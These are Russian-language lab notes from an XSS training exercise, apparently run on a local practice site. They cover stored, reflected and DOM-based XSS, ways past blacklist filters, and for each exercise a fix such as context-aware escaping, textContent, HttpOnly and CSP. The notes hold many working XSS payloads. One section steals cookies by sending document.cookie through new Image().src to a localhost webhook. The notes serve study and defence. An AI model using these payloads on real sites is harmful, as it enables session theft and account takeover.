# LABS

## STORED XSS 1
- payload сохраняется на сервере. запуск любого js.
- уязвимы и поле "имя", и поле "текст"
```html
<script>alert('morevna')</script>
```
or
```html
<img src=x onerror=alert(document.cookie)>
```
- Как работает: комментарий сохраняется на сервере. каждый раз при заходе на страницу сервер отдаёт все комментарии как есть, включая payload.
- Как исправить: экранирование спец.символов, текст должен отображаться как текст, не как код.


## STORED XSS 2
- payload сохраняется на сервере, запуск js через атрибут title=
- уязвимо поле "имя"
```html
"> <img src=x onerror="alert(document.cookie)"> <!--
```
- Как работает: `">`  закрывает тег раньше времени, дальше свой payload, браузер исполняет его как код.
- Как исправить: ээкранировать кавычки и угловые скобки в имени.
- 

## STORED XSS 3
- payload сохраняется на сервере. запуск js через разрыв строки в JS-коде
- уязвимо поле "ник"
```javascript
'); alert('morevna'); //
```
- Как работает: можно добавить кусок JS прямо в код. на выходе `greetPlayer('');  alert('morevna'); //');`
- Как исправить: экранирование при вставке строки в JS.


## REFLECTED XSS 1
- параметр ?q= в адресе, не сохраняется
```
/reflected/1?q=<img src=x onerror=alert('morevna')>
```
- Как работает: сервер берёт q из адреса и сразу вставляет в страницу. Работает только у того, кто откроет именно эту ссылку — само по себе никуда не "прилипает".
- Как исправить: экранирование спец.символов в q перед вставкой в HTML.


## REFLECTED XSS 2
- ?name= попадает в value=
```
/reflected/2?name="><img src=x onerror=alert('morevna')>
```
- Как работает: `">` выходит из кавычки value и из тега input.
- Как исправить: экранировать кавычки в name.


## DOM XSS 1
hash #guest=, на сервер вообще не уходит
```
/dom/1#guest=<img src=x onerror=alert('morevna')>
```
- Как работает: JS в браузере читает часть адреса после # и сам вставляет её через innerHTML. Сервер этого не видит, payload появляется в странице, уже когда отработал JS.
- Как исправить: textContent вместо innerHTML, тогда код не выполняется, а показывается как текст.


## DOM XSS 2
- то же самое что DOM 1, но через обычный параметр ?q=, не hash
```
/dom/2?q=<img src=x onerror=alert('morevna')>
```
- Как работает: JS читает q и вставляет через innerHTML, сервер payload не отдаёт (в исходном коде его нет), только после того как JS отработает.
- Как исправить: textContent вместо innerHTML, тогда код не выполняется, а показывается как текст.

---

# ПРАКТИКА 1
1. поле "О себе", сохраняется: `<img src=x onerror=alert(1)>`
2. ?tag= в адресе: `/practice/1/2?tag=<img src=x onerror=alert(1)>`
3. поле "Имя", title=: `"><img src=x onerror=alert(1)>`
4. ?link= в href ссылки, нужен клик: `/practice/1/4?link=javascript:alert(1)`
5. #city= через JS: `/practice/1/5#city=<img src=x onerror=alert(1)>`
6. поле "Текст" объявления уязвимо (заголовок экранируется): `<svg/onload=alert(1)>`
7. ?promo= в поле ввода: `/practice/1/7?promo=" onfocus=alert(1) autofocus x="`
8. поле "Ник", разрыв JS-строки как в lab 3: `');alert(1);//`
9. ?code= попадает в textarea, сначала закрыть тег: `/practice/1/9?code=</textarea><img src=x onerror=alert(1)>`
10. живой предпросмотр без сервера: `<img src=x onerror=alert(1)>`

Исправление везде одно и то же  - экранирование под место вставки.

---

# ПРАКТИКА 2
Тут уже есть фильтрация, но ее можно обойти.

1. `/practice/2/1?q=<img src=x onerror=alert(1)>` - блокируют `<script` и `onclick`, а onerror забыли
2. `/practice/2/2?id=" onfocus=alert('morevna') autofocus x="`. тут "лог" фильтрует и оставляет только буквы/цифры, 
но смотреть надо на атрибут value (туда payload попадает без изменений)
3. из url вырезают < и >. без тегов просто `javascript:alert('morevna')` как адрес ссылки
4. слово alert вырезается фильтром. тогда так - `<img src=x onerror=confirm(1)>`
5. `/practice/2/5?color=red"><img src=x onerror=alert('morevna')>` кавычка внутри style= не экранируется, поэтому сначала
выход из атрибута, потом свой тег
6. имя файла прямо в src= картинки без обработки: `x" onerror=alert('morevna') x="`
7. нужен Base64, обычный текст не проходит. `/practice/2/7#b64=PGltZyBzcmM9eCBvbmVycm9yPWFsZXJ0KDEpPg==` это
закодированный `<img src=x onerror=alert(1)>`, страница сама его декодирует и вставит.
8. payload внутрь JS-объекта на странице: `light"};alert('morevna');//`
9. в поле "E-mail" фильтр есть, в "Ник" забыли сделать. туда вставить `"><img src=x onerror=alert('morevna')>`
10. ?page= становится src у iframe, значит `/practice/2/10?page=javascript:alert('morevna')`

чёрный список слов не работает, всегда есть синоним или другой контекст. норм делать через allow-list +
экранирование под конкретное место.

---

# ПРАКТИКА 3 — кража cookie

webhook: `http://localhost:3847/practice/3/hook?lab=НОМЕР&c=ДАННЫЕ`
результат внизу /practice/3, "Журнал webhook"
cookie для кражи: vault_session, vault_role, vault_flag

базовый payload:
```html
<img src=x onerror="new Image().src='http://localhost:3847/practice/3/hook?lab=1&c='+encodeURIComponent(document.cookie)">
```
document.cookie — это все куки страницы. encodeURIComponent делает их безопасными для вставки в адрес. new Image().src
создаёт невидимую картинку с адресом своего сервера, браузер пытается её загрузить и вместе с запросом утекают куки.

1. поле с текстом, сохраняется: `<img src=x onerror="new Image().src='.../hook?lab=1&c='+encodeURIComponent(document.cookie)">`
2. ?order= в поле ввода: `/practice/3/2?order=" onfocus="new Image().src='.../hook?lab=2&c='+encodeURIComponent(document.cookie)" autofocus x="`
3. #note= в адресе: `/practice/3/3#note=<img ... onerror="...">`
4. поле "Имя", title=: `" onfocus="new Image().src='.../hook?lab=4&c='+encodeURIComponent(document.cookie)" autofocus x="`
5. ?next= в ссылке "Продолжить": `/practice/3/5?next=javascript:void(new Image().src='.../hook?lab=5&c='+encodeURIComponent(document.cookie))`
6. ?s= в статусе на странице: `/practice/3/6?s=<img ... onerror="...">`

HttpOnly на cookie. тогда JS их вообще не читает
+ CSP, чтобы страница не могла слать данные на чужие сервера
+ экранирование
